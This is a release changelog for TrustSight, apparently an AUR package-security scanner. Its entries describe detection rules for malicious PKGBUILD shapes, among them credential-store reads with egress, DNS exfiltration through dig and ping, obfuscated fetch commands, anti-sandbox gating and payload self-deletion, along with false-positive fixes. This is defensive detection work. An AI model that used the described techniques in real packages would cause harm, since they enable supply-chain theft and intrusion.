<!-- description: Release history for TrustSight: what changed in each version, why it changed, and what a change means for existing databases, baselines and configurations. -->

# Changelog

## [0.34.0] - 2026-12-30

### Added

- **Seed downloads and preinstall analysis show progress.** `inspect`, `review`, `preinstall` and `sbom` pass a download-progress factory into automatic release seed import. `preinstall` also shows a spinner while fetching AUR metadata and analysing each package, stopping it on every exit path; JSON modes keep output clean, and `review` stops its init spinner before the seed download bar.

### Fixed

- **MFP false positives from the 27/12/2026 watcher triage.** Tighten manifest, checksum, dependency, identity, signing and hook rules so lockfile version churn, documented key rotation, verified repacks, generated content and routine build idioms are not scored as attacks. NOVELTY and SOURCE_BUCKET keep their calibrated priors; D003 now follows build-time reach rather than check-only dependencies, and U011 still fires when a lockfile moves to a different registry host.

### Changed

- **Routine notices report counts instead of listing every name.** The missing `trusted_domains.toml` notice is logged once per process rather than on every URL lookup, and rule-file lint notices report the count of missing or outdated rules without naming each one.

## [0.33.0] - 2026-12-15

### Added

- **Dev-gating and environment-keyed dormancy detection.** H110 flags a fetch, decode or execute sink gated on whether an unrelated tool or module is present; H111 an opaque companion data file consumed by a deserialisation loader; H112 interpreter-start persistence (`.pth`, `sitecustomize`, rc file, `LD_PRELOAD`); H113 a mutable JSON/paste store or bare-IP fetch; H114 credential-store reads with minting or egress; H115 a stealer-shaped change later reverted clean; H116 an anti-sandbox absence check guarding a sink; H117 an in-memory execution sink. A017 adds eBPF kernel-load capable artifacts, G017 cross-package conditional pairing, and G018 a token-worm burst window. The contract gains the `environment_keyed` coverage gap.

### Fixed


- **X002 resolves a PATH lookup instead of calling it an assembled name.** `$(which selinuxenabled)` in an install hook is a capability test, and `$(command -v cmake)` is the same fact written inline: the command word is a tool already on PATH, so nothing is hidden. The assignment form (`x=$(which sed)`) was already exempt; the inline form now is too, while `$(curl …)` still yields because that substitution does run fetched text.
- **U011 compares a registry identity, not the artifact filename.** An npm lockfile stores the resolved tarball, so `registry.npmjs.org/@e/pi-ai/-/pi-ai-1.6.1.tgz` becoming `…-1.6.2.tgz` read as a repository move and fired on every version bump. A versioned artifact filename is cut before the identities are compared; a registry, org or path change still fires.
- **H082 exempts a script the package's own tree ships.** The unattributed arm pairs a fetch with a later execution by order, so `fetch -o data.tar` in `prepare()` plus the project's own `python tools/package/desktop.py` in `build()` read as one chain. When the tree manifest lists the executed file, it came with the package and is not the payload; without a manifest the arm pairs exactly as before.
- **MFP fixes from the 2026-12-11 watcher triage (158 alerts).** E002 no longer reads single-line or appended `sha256sums` arrays as encoded payloads (the stripper kept balanced-paren lines whole). `huggingface.co` and `media.githubusercontent.com` classify as known raw-hosting buckets instead of unknown. Novelty normalization strips bare versions (`-v2-`, tag segments) so routine bumps stop reading as first-seen URLs. U011 collapses per-artifact origin changes to one finding per destination host. X002 stands down on literal-default compiler words (`${CC:-cc}`) and `env -i` sanitized runners; X024 stands down on quoted self-filtering flag pipelines and `rm -rf` of a variable the recipe made with `mktemp -d` under `$srcdir`; H025 applies the same flag-filter stand-down. C025 stands down for prebuilt `-bin` recipes. H063 reports INFO when an epoch is introduced together with a `pkgver` move.
- **The pacman and vercmp tools resolve under the trusted path only.** The build-host lookups no longer inherit a package-controlled `PATH`.
- **The test suite runs against the checkout's `src/`.** A stale system install can no longer shadow the tree under test.
- **X002, U011 and H082 stop firing on benign shapes** (`$(which tool)` capability tests, versioned npm artifact filenames, and scripts the package's own tree ships).

### Performance

- **One scanned recipe does fewer sandbox round-trips.** `split_lines` memoises by content, so equal diff texts rebuilt by different stages share one tokenizer call; a 199 KB diff drops from 31 to 8 line requests. H077 combines its 63 parse-time fetch fragments into one alternation per line instead of 63 Python-level searches, and host extraction for URL and IOC classification is cached.
- **Repeated rule and config work is memoised** on the config stamp: shipped-rule fields, generated rule patterns, shell command-start parsing, variable-table construction, and the scan-scoped config stamp. One metadata provider is reused per process.

### Changed
- **The weekly calibration of 07/12/2026 is decided.** A011, A012, A013, A014, A015, A016, C035 and H109 measured 0 live triggers that week (H109 fired once, on `nvdriver-git`) and stay report-only at weight 0 in the anergy ledger until a corpus rate exists; C001 keeps its conditional signed-baseline downgrade. G016 and S011 were already decided at weight 0.

## [0.32.0] - 2026-11-26

### Added

- **The A series has an artifact acceptance corpus.** `tests/fixtures/l9-corpus/` holds a positive and a near-miss negative per artifact rule across the manifest, upstream and release lanes, 26 real benign controls produced from built packages, and a real `makepkg` artifact with the manifest extracted from it. `scripts/artifact_manifest.py` is the reference producer, and `gate_l9_corpus` runs the corpus in the calibration gate set.
- **The batch L9 lane takes an operator handoff.** `trustsight full-aur verify --manifest-dir DIR` reads one `<package>.json` per package, holding either the manifest array or `{manifest, declared}`. Only the read-role worker parses those bytes; the parent never does.

### Fixed

- **A001 and A005 read the recorded mode.** A manifest that carries the real mode (`0o4755`, `0o666`) no longer needs duplicated setuid/world-writable booleans, and a directory's execute bits are not an "unusual executable".
- **A003 resolves sonames through `provides` and the closure.** The linked-library comparison accepts a soname named by a declared `provides` entry or by the dependency closure's `libs`, instead of comparing a soname to a package name. On the 26 benign controls it falls from 327 findings to 3, all genuinely undeclared optional links.
- **The batch lane cannot read outside its manifest directory.** Package names are validated before a path is built, the resolved file must stay inside `--manifest-dir`, and a symlink or FIFO there is not a manifest.
- **The producer is bounded.** It streams the archive digest, caps `.PKGINFO`/`.INSTALL` reads, refuses a decompressed archive past its byte budget, and drops member paths that escape the package root.
- **The coverage ledger counts the real benign controls.** The A rules are now measured against the 26 benign manifests rather than their own crafted positives: A003 and A005 keep a measured benign floor, and A002/A007/A008 report `cold_only` instead of pretending a positive fixture is benign coverage.

- **Cluster context no longer alerts on every member.** Ownership transitions, adoption bursts, maintainer-baseline deviations and new packset families still describe the corpus, but a member is only announced when it has its own scored finding.
- **C001 stands down when a VCS checksum moves from SKIP to a real digest.** Populating the hash is a verification improvement, not a surgical swap.

- **C001 no longer fires across a version bump.** A bump that also adds a fetch or a script execution is C036 at MEDIUM; C001 stays on the stable-version shape its name describes.
- **H064 no longer reads a `conflicts` entry as a `provides`/`replaces` claim.** A conflict refuses co-installation without claiming the name, so it does not name scope expansion.

## [0.31.1] - 2026-11-26

### Added

- **Anergic findings have a separate observation stream.** Every scan reports its report-only findings with the rule id, weight and anergic marker, so calibration can read a denominator that is not limited to alerted packages. The watcher feed exposes them through `show anergic`, both in the feed and on package report pages.

### Fixed

- **A016 is wired into the upstream lane.** The release-asset comparison now fetches the matching forge tag archive, compares both bounded inventories and reports a build input missing from the tag or a differing file. The archive root is stripped before comparison, and a tag read that fails is a named boundary, not a clean result.

## [0.31.0] - 2026-11-25

### Added

- **S011 reports self-referential payload teardown.** It covers `$0`/`$BASH_SOURCE` deletion, payload erasure after execution, orphaning, destructive `EXIT` traps, `exec` replacement and empty-executable corpse forgery. Backgrounded subshells are treated as the same orphan shape as `nohup`, `setsid` and `disown`. It ships INFO at weight 0 and anergic; R099/R104 remain the broader trap rules.
- **G016 reports account blast radius as bystander context.** A package that fires a curated payload rule or FATAL is joined to the other packages its account had processed in the same cycle. The finding is INFO, weight 0 and anergic; siblings are named but never scored, and the account is not called compromised.
- **Sandbox workers have a staged teardown contract.** Workers now have one-shot effector teardown, a bounded corpse record, continuous anchor checks for uid, cwd, `no_new_privs` and network namespace, and a restart budget that shuts the pool down after three failed replacements in a minute.
- **H109 covers build helpers executed from a secondary source.** The rule reports a script run from a declared source that is a different org from the package's upstream and is a VCS clone or has no checksum. It ships anergic at weight 0; the 2025 CHAOS RAT shape is its positive control.
- **A016 compares a release asset with its tag tree.** The upstream lane can now use the archive inventory to report a build input present only in the asset, or a content mismatch. It ships anergic at weight 0 and ignores generated autotools files.
- **Archive parsing returns a bounded inventory.** `parse_upstream_archive` records `(name, size, sha256)` for up to 4,096 members without retaining or materialising content; going over the cap refuses the archive.
- **S009 and S010 cover privileged system mutation.** S009 reports privileged accounts, udev `RUN` rules and kernel-module loads in PKGBUILDs; S010 covers service-kill units and their paths.
- **The rule lifespan gate fails stale live rules.** It reads the rule-health document from the offline lab and fails a live rule past its review horizon without a disposition. It proposes demotion and never edits the anergy ledger.
- **The coverage ledger records when it was measured.** Readers can tell how fresh a ledger disposition is rather than assuming the current tree.

### Fixed

- **Bypass probes are closed across the structural, crossfire and correlation lanes.** This includes array slices and indirect checksum indices, `printf -v` and `read` assignments, command splicing, busybox and manager aliases, dynamic fetch arrays, encoded blobs, endpoint ports and IPv6 spellings, IDNA and dot-segment URL joins, maintainer aliases, adoption and creation-burst families, campaign-scope joins, eval-mediated execution, and the missed fetch clients (`aws s3`, `gsutil`, `b2`, `ssh`, `cvs`).
- **X002 no longer scores array literals as split commands.** A word carrying list punctuation is data; `c"u"rl` and the ANSI-C spelling still match.
- **U003 scores once per host, not once per manifest.** Example, integration, test, CI and documentation manifests no longer contribute, so a two-line monorepo bump cannot reach 100 from the same host repeated across files.
- **The 2026-11-19 and 2026-11-20 MFP triages are cleared.** H032/H042 resolve a staged `test_home`; H101 stands down a `-git` package tracking its own VCS source; C033 stands down a wholesale file rewrite; H091 keeps an inline comment from truncating a checksum array; H089 closes a heredoc on a context line; C015 masks quoted prose; H069 is scoped to `build()`; and SOURCE_BUCKET knows the vendor hosts and explicit shared-store prefixes.
- **Official dependencies no longer resolve to AUR `-git` providers.** Official membership is checked before the virtual `Provides` alias, so `libx11`, `libxext`, `libxi` and `hicolor-icon-theme` stop falling through to their `-git` variants.
- **G008 claims first-seen adoption once per account.** A repeat sweep is G003's signal, not novelty.
- **The egress proxy defaults to loopback.** The library and CLI no longer bind the CONNECT proxy to all interfaces; compose opts into a wildcard bind explicitly on its internal network.
- **X019 resolves DNS exfiltration prefixes.** `command`/`builtin` and absolute-path forms of `dig` and `ping` now match like the other command-prefix fixes.
- **The seed builder folds duplicate hashes before writing `maintainers.jsonl`.** Historical names with nested angle groups normalise twice to the same hash; the duplicate rows violated the importer's primary key and inflated the published maintainer count.
- **The duplicate zip-member warning is silenced for the known benign shape.** Reported by nursoda.

### Changed

- **The shipped `[seed] baseline_tag` advances to `baseline-2026-11-21`.** The new seed records 195,023 source URLs, 224,423 dependency names and 43,815 unique hashed maintainers, including 23,252 zero-count aliases. The previous seed missed 68% of the current metadata maintainer names.
- **The immune-system explanation is the brand spine.** The README and docs home now lead with "An immune system for the AUR", with the full mechanism map, biological sources and explicit limits wired into navigation.
- **CI pins `astral-sh/setup-uv` to v10.4.0.**
- **The harness pin tracks the 0.30.0 rule engine.**

## [0.30.0] - 2026-11-18

### Added

- **L9 artifact rules inspect shipped content and ELF metadata.** The artifact
  manifest may carry bounded content for `.hook`, `.rules` and `.install`
  files; A011 reports a broad hook trigger, A012 a fetch or user-path program,
  and A013 a udev rule that runs a program. A014 and A015 report an unsafe
  ELF runpath and a packed or encrypted ELF section. All five are anergic and
  report at weight 0 until calibrated.
- **L9 manifests are parsed and inspected in the read-role sandbox.**
  `trustsight verify-build` and `TrustSight.verify_build` send raw manifest text
  to `sandbox/manifest_worker.py`; the parent never parses attacker JSON and
  never calls the artifact inspector directly. Bounds produce `l9_partial` with
  limits, and a dead, timed-out or unavailable sandbox is `l9_unavailable`
  with no in-process fallback.
- **Findings carry descriptive CWE and remediation metadata.** The labels do
  not change scoring, matching or the report's evidence claims.
- **CycloneDX 1.5 SBOM export.** `trustsight sbom <pkg>` and
  `TrustSight.sbom` export the package, its declared sources and its
  dependency components, with findings attached to the component their
  evidence names. VCS, `SKIP` and unchecksummed sources are marked opaque.
- **C035 reports an occupied operator-owned namespace.** The `[namespaces]`
  section names hosts and path prefixes the operator owns; a declared source
  or upstream URL on that host under another owner is C035, anergic at weight
  0. The section is part of `config_fingerprint`.
- **W015 reports ambiguous source archives.** Duplicate normalised members,
  overlapping member data ranges and GNU sparse headers are reported as a
  weight-0 archive-structure boundary instead of silently selecting one view.
- **`trustsight diff` compares against the last stored analysis.** It reports
  the previous and current score and band, the score delta, and new and
  resolved findings. It is presentation only and never changes stored history.
- **Threat coverage is generated from the registry.**
  `docs/reference/threat-coverage.md` lists every rule with its vector, stage,
  category, layer, severity, weight, CWE and boundary state. The
  `threat coverage matches the registry` and `artifact ranges end at the
  catalog` gates fail on drift.
- **Deterministic source-tree attestation.** `trustsight-attest` records or
  checks a SHA-256 tree digest without running `makepkg`; `--list-unpinned`
  lists VCS, `SKIP` and unchecksummed declared sources, and the same list is
  stored in the attestation document. `trustsight-gate --attest FILE --dir DIR`
  writes it only after approval. Output is atomic, bounded, and refuses a tree
  that changes while it is being hashed.
- **The documentation site publishes an agent-discovery surface.**
  `docs.trustsight.org` now serves `robots.txt` with explicit AI-crawler
  groups and Content-Signal preferences, RFC 8288 `Link` headers, an RFC 9727
  API catalog, an AI catalog, an agent-skills index, an MCP server card,
  protected-resource metadata, `auth.md`, a docs-navigation `SKILL.md`, and
  WebMCP tools that search the documentation index and open a page.

### Fixed

- **SBOM checksum attribution and size bounds are hardened.** Empty checksum
  entries no longer shift every later source onto the wrong hash; dependency
  component refs remain unique after sanitisation; evidence traversal is
  depth and count bounded; and a document over the export cap is refused
  instead of serialised.
- **The H100 cache-refresh exemption no longer exempts every `command`.**
  `command -v` probes and the named cache refreshers remain inert; a
  `command` wrapper around a fetch or executor is still behaviour.
- **Entropy checksum stripping only recognises a top-level `*sums` array.**
  A printer or comment that merely spells the array name can no longer hide
  the following added lines from E001/E002.
- **A014 rejects `$ORIGIN` escapes to the filesystem root.** `$ORIGIN/..`,
  `$ORIGIN/../..`, a direct `/` and duplicate-slash temp paths are now unsafe;
  `$ORIGIN` below its package directory remains safe.
- **C035 normalises paths before comparing namespaces.** Percent-encoded and
  literal `..` segments can no longer hide an occupied namespace, and the
  owned prefix and URL path are compared case-insensitively. Malformed source
  URLs are skipped rather than raising.
- **A012 no longer misses a printer piped to an absolute shell path.**
  `echo ... | /bin/sh` is still in scope, while a printer that only mentions a
  client or path remains quiet.
- **Attestation fails closed.** Unreadable directories, read/stat races,
  oversize documents and interrupted serialisation are named refusals; a
  failed write leaves the previous attestation intact.
- **Manifest requests use an explicit operation field.** A package file whose
  name matches a worker sentinel such as `__srcinfo__` can no longer be
  mistaken for a different parser operation.
- **Artifact worker results are checked field by field.** Unknown finding
  fields and raw control characters are refused, and the bounded inspector
  treats a non-list manifest as an invalid, truncated input rather than
  iterating it.
- **Attestation bounds the walk itself.** Directory and entry counts are
  capped before traversal, a symlinked `PKGBUILD` is not followed, and
  `--check` re-derives the VCS/`SKIP`/unchecksummed inventory so tampering
  with that metadata alone is refused.
- **A notification no longer invents a full-addition diff for an unchanged
  adoption.** When no previous recipe revision was retained, the ownership
  event carries no diff instead of rendering the whole PKGBUILD as new; an
  empty retained recipe is treated the same way.
- **The 2026-11-17 triage fixes are included.** X024 accepts a filter that
  rewrites its own flags variable; C021 is the `checkdepends` shape it
  documents; E001/E002 ignore checksum arrays; D004 recognises an ecosystem
  prefix on its own pkgbase; H100 treats cache refreshers as inert; G004
  keeps one project's packagings together; and the exact official and forge
  hosts found by triage are bucketed.
- **The 2026-11-18 triage fixes are included.** R010/R011 read the added
  lines only; H106 stands down for a canonical registry override; registry
  endpoint URLs stop carrying `SOURCE_BUCKET`/`NOVELTY`; G003 recognises one
  predecessor across a batch; and `load_rules` backfills `added_only` and
  `include_comments` for an existing `rules.toml`.
- **Terminal output from stored and package-controlled fields is sanitised.**
  `trustsight diff` cleans the stored timestamp and bands, and
  `trustsight-attest --list-unpinned` cleans the package-controlled source
  names and URLs.

## [0.29.2] - 2026-11-17

### Fixed

- **H002 accepts the per-architecture checksum form.** A recipe with
  `sha256sums=()` beside `source_x86_64` and `sha256sums_x86_64` is the
  documented makepkg layout, not an emptied checksum list. The rule reads the
  scoped arrays first and stays silent only when every scoped source has a
  real digest.
- **H031 stops reading the Renovate note as part of the version.** A trailing
  shell comment on `pkgver` is stripped while quoting is still visible, so a
  quoted `#` and a `#commit=` fragment are preserved.
- **SOURCE_BUCKET and C005 recognize vendor release hosts.** The Orthanc
  project server, OmniGet, SpigotMC Jenkins, Qoder OSS and Cloudsmith are
  vendor distribution channels, not unknown hosting.
- **The release image has writable state directories.** The image now creates
  `/data` and `/var/lib/trustsight` as the `ts` user, so the db-writer and
  feed-signer named volumes inherit the right ownership. The smoke also
  chowns the bind-mounted socket directories.
- **The watcher compose can be overridden by the image under test.** The
  watcher and db-writer no longer hardcode `latest`, and the image smoke
  waits for each socket service before probing it.

### Changed

- **The harness pin follows the 0.29.1 core declaration.** The replay job
  measures a harness that declares the version this checkout ships.

### Stats

- 9 commits since v0.29.1
- Package version 0.29.2 (Beta)

## [0.29.1] - 2026-11-16

### Fixed

- **The watcher runs under the shipped AppArmor profile on Debian 13.**
  The profile now permits SQLite locks, UDP DNS, netlink, `/etc/hosts`,
  cgroup reads, signals, user-namespace maps, `pivot_root` and the `/app`
  directory read. The previous profile denied the parser worker at
  user-namespace setup or `pivot_root`, which surfaced as a cycle failure.
- **Parser workers stop writing bytecode into the stdlib.** Workers launch
  with `-I` and `-B`, and the image precompiles the standard library. This
  keeps `PYTHON*` variables out of the worker while avoiding `mknod` denials
  under AppArmor.
- **The image smoke test uses the watcher profile.** Docker's default
  profile denied the parser mount, which prevented the v0.29.0 image from
  reaching the push step. The workflow loads the shipped profile and runs
  the smoke under it.

### Changed

- **Watchtower tracks stable release images.** The `latest` tag still moves
  only for stable releases. The docs now describe the supported setup:
  use the registry image, keep the previous image with
  `WATCHTOWER_CLEANUP=false`, and reload the host profile before a release
  that changes the parser sandbox.

### Documentation

- **The host deployment guide records the AppArmor findings.** It covers
  the SQLite `k` permission, DNS and netlink rules, cgroup reads, signal
  permission, user-namespace maps, `pivot_root`, bytecode precompilation,
  the systemd userns policy, upstream activation, full-depth walks and
  Watchtower operation.

### Stats

- 13 commits since v0.29.0
- 12 files changed, +194 / -29
- 9,405 tests across 278 files
- Package version 0.29.1 (Beta)

## [0.29.0] - 2026-11-16

### Security

- **One-line notices are cleaned before Rich sees them.** The sandboxed `print_colored` renderer escaped markup but did not remove terminal escape sequences, so a package-derived message passed through a CLI notice could still repaint the terminal. It now runs the message through `clean` first.
- **Gate targets cannot be option-shaped.** Target names read from `.SRCINFO` are validated before they reach a command line, and the `pacman -Qq` probe now uses `--` so a name beginning with `-` cannot be read as a flag.
- **Seed archives cannot smuggle Windows paths.** Member names containing NUL or backslashes are refused, and the resolved extraction target must stay under the destination.
- **Package-derived notices cannot carry terminal escapes.** The render boundary strips control sequences before printing.

### Fixed

- **The upstream lane no longer downgrades a credential failure to an
  anonymous read.** A keyring that is locked or refuses now records
  `upstream_scan_token_unavailable` and skips that archive, instead of
  silently fetching without the configured token. `trustsight auth login
  --file` also refuses group/other-readable, non-regular or oversized token
  files, and an invalid `min_checksum_bits` falls back to the 256-bit floor
  rather than aborting the scan.

- **C022 no longer fires when a signature is introduced.** A diff that drops
  the strongest checksum array while adding a `validpgpkeys` entry *and* a
  detached `.sig`/`.asc` source is an integrity upgrade, not a downgrade:
  makepkg verifies the signature independently of the hash. The key change is
  left to H078/T001/T003, so the same diff is not counted twice (the
  lttng-tools 2.16.0 shape: sha512 -> sha256 + `.asc` + validpgpkeys scored
  100).
- **Four rule shapes that misfired in the 2026-11-16 watcher triage are narrowed.** X015 no longer reads a printed install hint as scheduled work, X014 no longer treats a JVM `-D` system property as code, C011 and SOURCE_BUCKET recognize the add-on store and Google project source hosts, and C033 measures surviving prose only in the files that lost comments. Each correction keeps its true-positive twin.

- **Seven rule shapes that scored benign packaging work are narrowed.** The 2026-11-14 watcher triage produced no true positives from 27 alerts; each correction below keeps its true-positive twin.
  - H081 no longer reads an argument continued with `\` as a command position (`install -Dm644 -t DEST \` + `"$srcdir/p/LICENSE"`).
  - X011 stands down on `opam install --fake`, which registers a system package without fetching or building anything.
  - H077 consults the current recipe when the hunk omits the enclosing function header, so a fetch inside `prepare()` is not parse-time.
  - X005 no longer treats `2>`/`&>` or a write to `/dev/null` as a write, so a defensive `grep '/home/…/' 2>/dev/null` is not a profile write.
  - H082 no longer attributes an execution under `/usr`, `/bin`, `/sbin`, `/lib`, `/opt` or `/etc` to an earlier fetch; a build cannot have fetched a system tool into place.
  - C001 no longer counts compiling a `.c`/`.rs` source file as a new code capability on a version bump.
  - C022 only reports a checksum downgrade when the best retained array is weaker than sha256; removing a redundant sha512/b2 is not a downgrade.
- **Dependency and naming rules stop reading declared companions as impersonation.** D001/D002 stand down for names the watcher already has a `packages` row for; H064 reports an added `conflicts` entry at weight 0 (a refusal is not a name claim), and D005 skips a conflict whose name the recipe also provides/replaces.
- **Published figures are recalibrated to the narrowed rules.** The locked-corpus measurement moved to 74.5% benign zero-rate, 6.6% above the 20-point threshold, 29.7% ruleset trigger rate and 93.4th percentile; `tests/fixtures/published-figures.json` and the docs that quote it carry the measured values. The suite figure is 9,410 tests across 278 files.
- **The six upstream-lane rules are classified in the coverage ledger.** A009/A010 (archive ELF and setuid files) and U013/U014/U015 (local upstream workflow and manifest signals) carry deferred `add_artifact_or_manifest` plans; W014 is a boundary and classified `pseudo`. The ledger now covers all 313 catalog ids, and the rebuilt ledger also records the post-C022 fire rate (22 -> 6 on the locked corpus) that the earlier ledger predated.


### Calibration

- **The weekly anergy review kept the remaining uncalibrated rules report-only.** A009, A010, G015, H009, H010, H011, H012, H013, T008, T009, T010, T011, T012, U013, U014 and U015 were promoted with an explicit weight of 0 and `decided_in: 0.29.0`; none had a validated true-positive twin plus a quiet benign replay in the reviewed window. C001 remains conditional because the signed `upstream_hash` corroboration still covers the corpus.

### Added

- **The watcher runs the full dependency walk with the upstream lane on.**
  The shipped `docker-compose.watcher.yml` sets `--depth -1` and both
  `TRUSTSIGHT_UPSTREAM_SCAN_ENABLED` and
  `TRUSTSIGHT_UPSTREAM_SCAN_ARCHIVE_FETCH`; local `review`/`inspect` remains
  fetch-free, and the upstream checks still apply (allowlisted forge,
  checksum-gated archive, bounded sandboxed parse).  A provider token is
  recommended for AUR-wide runs and is mounted as a `0600` file, never put in
  the compose environment.

- **Every unmeasured rule is classified.** The coverage gate now requires a disposition for every rule with no benign source, not only the rules a stratum expects. All 171 unmeasured ids carry a reviewed bucket: benign shape, history/warm, cycle corpus, git history, artifact/manifest, benign-twin triage, attack-only, not-measurable, or pseudo. New plans (`add_cycle_corpus`, `add_git_history`, `triage_benign_twin`) make the multi-package, git-history and attack-twin work explicit instead of leaving those rules as unlabelled zero-fire gaps.
- **The public watcher publishes dependency-walk coverage.** Every `trustsight.scans` record now carries a bounded `dependency_analysis` summary: the requested depth, dependencies examined, deepest level reached, whether the walk was truncated, and the identities of dependencies that independently cleared the review threshold (full dependency findings stay out of the signed document). The feed stores the summary and renders it on the package page, so a reader can tell a completed direct-only walk from a truncated deep one.
- **`full-aur` accepts `--depth`.** The watch loop already accepted a depth internally but the CLI never defined the option, so a watcher could only change it through `[depth] levels`. The option now reaches both `--watch` and single-shot cycles, prints the effective depth in the watch banner, and rejects values below `-1`. The shipped watcher compose file uses `--depth -1`, subject to the existing 8-level and 200-node per-root ceilings.
- **G015 reports sleeper adoption campaigns.** {#sleeper-adoption-campaign} A multi-account cohort of dormant adopted packages is joined when the same maintainers reactivate most of it after a cooling-off period. The base finding is MEDIUM and alert-only; a curated payload or takeover signal raises it to HIGH. G015 primes campaign state on both severities and never adds its severity to a member's score.
- **Provider credentials are safe by default.** `trustsight auth
  login|status|logout` stores a GitHub/GitLab/Codeberg/Bitbucket token in the
  OS keyring (optional `keyring` extra), or reads a systemd credential, a
  `0600` file or the environment. A keyring that refuses fails closed, a
  `Secret` redacts itself in every rendering, and a token is provider-scoped so
  it is never sent to another host (A18). The token is never an argument, so it
  cannot land in `ps` or the shell history.

- **The upstream-scan safety core.** `trustsight.upstream_scan` validates a
  declared upstream against an exact forge allowlist (with operator
  `allowed_hosts_extra`), refuses userinfo/ports/IP-literals/non-HTTPS, pins a
  routable DNS answer (a private/loopback/metadata answer is refused), and
  exposes a checksum-gated archive fetch that parses nothing until a strong
  declared digest verifies. The transport is injected, so the core imports no
  network and the reviewed egress module can be wired separately.

- **The upstream-scan lane reads the declared source archive (opt-in).** With
  `[upstream_scan] enabled`, the server-side watcher fetches an allowlisted
  forge source whose strong checksum pins it, verifies the checksum, and
  extracts dependency manifests in the read-role manifest worker (absolute and
  `..` paths, links and bombs refused). The texts join the existing
  manifest-state path as `upstream/<path>`, so U001-U006/U011/U012 finally see
  the manifests most AUR packages ship only inside the source archive. The
  first observation is a baseline; a redirect is followed only to a fixed
  forge CDN and never carries the token. Off by default; the local analysis
  path stays fetch-free.

- **The upstream lane is hardened against SSRF and archive bombs.** The
  transport checks the *connected socket peer* against the pinned address
  (not just the pre-connect DNS answer), refuses every redirect except to the
  fixed forge CDNs, sends `Accept-Encoding: identity`, and clamps its byte and
  time ceilings. Archive extraction caps *decompressed* bytes with a limited
  reader and counts actual bytes read rather than declared sizes, refuses
  encrypted/symlink/oversized members, and the collector clamps its deadline,
  checksum floor and total manifest text. New gate: `upstream reads are
  bounded and pinned`.

- **Local CI shapes are reported (U013/U014).** With the opt-in upstream lane
  enabled, a fetched workflow that pairs a repository secret with an outbound
  transfer (U013), or that checks out full history and greps it for credential
  patterns (U014), is reported at weight 0 (anergic) beside the federation-fed
  U007/U008.

- **Signed upstream manifest observations are consumed locally (U015).** The
  server-side lane persists a bounded `upstream_observations` projection; a
  signed `upstream_manifest` baseline carries it, and the local U-series
  reports a matching `repo|pkgver` at weight 0 (anergic) without fetching.

- **Upstream source archives are scanned for artifact shapes (A009/A010).**
  With the opt-in upstream lane enabled, a fetched archive that ships an ELF
  binary (A009) or a setuid/setgid file (A010) is reported at weight 0
  (anergic). The bits and magic are read from the archive, nothing is
  extracted to disk or executed.

## [0.28.8] - 2026-11-13

### Fixed

- **The gate cancels cleanly on Ctrl-C.** Interrupting the approval prompt used to end with a `KeyboardInterrupt` traceback. The gate now prints `trustsight-gate: cancelled by user` and exits `10`, so yay and paru abort the transaction without a stack trace.
- **The gate hides the score and risk band by default.** The approval prompt now shows the version, verdict and findings; `--score` and `--risk` add the numeric score and band when debugging. The decision no longer frames a threshold debate at the prompt.

## [0.28.7] - 2026-11-13

### Fixed

- **Review uses the AUR PackageBase for split packages.** AUR stores one git repository per package base, but review fetched the installed split output's name. That repository is empty, advertised a zero-OID `capabilities^{}` line, and the proxy turned the rejected advertisement into `502`. Discovery, dependency entries and analysis now carry `PackageBase`; prefetch fetches each base once and clone/fetch is serialized per repository.
- **An empty repository advertisement is no longer a proxy failure.** The zero-OID `capabilities^{}` line is accepted as an empty repository, so a genuinely empty repository reports a normal Git result instead of `502`.
- **Review output is coloured on a terminal.** The render sandbox had `no_color=True` on every console, so panels were monochrome even on a TTY. Colour is now passed from the parent, enabled on a terminal unless `NO_COLOR` is set, and still forced by `FORCE_COLOR` or `TRUSTSIGHT_FORCE_RICH`.
- **A failed review card names its error.** The card shows the existing `error` field and labels a fetch timeout as `fetch did not complete` instead of `_TimeoutError`.

## [0.28.6] - 2026-11-13

### Fixed

- **`review` renders dependencies as plain data.** `evaluate_fact` passed `DependencyReport` objects to the Rich render worker, which serializes its payload as JSON, so a review with depth 1 failed with `Object of type DependencyReport is not JSON serializable` after analysis completed. Dependencies and IOC matches are converted to their dict shapes before any adapter sees them.
- **A finished progress bar ends with a newline.** The metadata download and analysis bars left the cursor at the end of the bar, so the next notice or prompt started on the same line. A non-transient progress stop now writes the newline.

## [0.28.5] - 2026-11-13

### Fixed

- **The gate tests ignore an inherited `TRUSTSIGHT_GATE_DISABLE`.** The AUR package's `check()` inherits the environment that invoked makepkg, so installing with `TRUSTSIGHT_GATE_DISABLE=1` made three main-path tests see the bypass and fail the package build. The gate test module now clears the gate environment before each test, and CI runs it once with the inherited value set so the isolation cannot regress silently.

## [0.28.4] - 2026-11-13

### Fixed

- **The gate compares the installed version, not a stale observation or the repository root.** A recorded analysis without commit ids used to fall back to the root commit, so a 0.28.0 to 0.28.3 update could include changes from 0.21.0 and report signing-key, maintainer, and source-URL novelty that did not belong to the update. When the installed version is known, the gate now selects the AUR commit that declared it and reports `comparison_base = "installed"`. The parent commit remains the fallback when no matching version is found.
- **The gate finds the hook terminal when `/dev/tty` is unavailable.** yay and paru can run the hook with a pty for stdio but no controlling terminal. The gate now tries fd 0, 1 and 2 after `/dev/tty`, so the approval prompt works in both managers instead of aborting with `no terminal for approval`.
- **The gate shows that inspection is running.** The report now prints a small ASCII spinner while the child analysis runs, or one plain `analyzing ...` line when the output is captured. A long inspection no longer looks stalled.
- **The AUR repository carries only the packaging files.** A release signature accidentally copied into the AUR checkout from 0.28.1 onward is removed, and the release guide now says to copy only `PKGBUILD` and `.SRCINFO`.

## [0.28.3] - 2026-11-13

### Fixed

- **Incremental AUR fetches complete through the validating proxy.** libgit2 can send several stateless upload-pack POSTs when a cached clone already holds history, but the proxy allowed one and rejected the rest as `too many upload-pack requests`. The proxy now carries validated `have` OIDs and `done` from each request, still rebuilds every `want` line from the advertised refs, and bounds the session at fifteen POSTs plus the ref advertisement. A cumulative response cap keeps repeated negotiation rounds from becoming repeated full packs.

## [0.28.2] - 2026-11-12

### Fixed

- **Three watcher false positives are closed at their detection shape.** C004 rebuilds the pre-change PKGBUILD when a hunk starts inside `source=()`, so a local source removed with its checksum is a deletion, not weakened verification. H100 treats continued `printf`/`echo` arguments as printed text even when the notice uses shell line continuations. SOURCE_BUCKET and C005 accept Epson's exact `download-center.epson.com` host as an official distribution host.

## [0.28.1] - 2026-11-12

### Added

- **A side-by-side `trustsight-dev` recipe.** `packaging/dev` derives its version from `git describe`, builds the parent checkout in place and keeps its state isolated from the released package, so the development build can be installed next to `trustsight` without sharing config, cache or database paths.

### Fixed

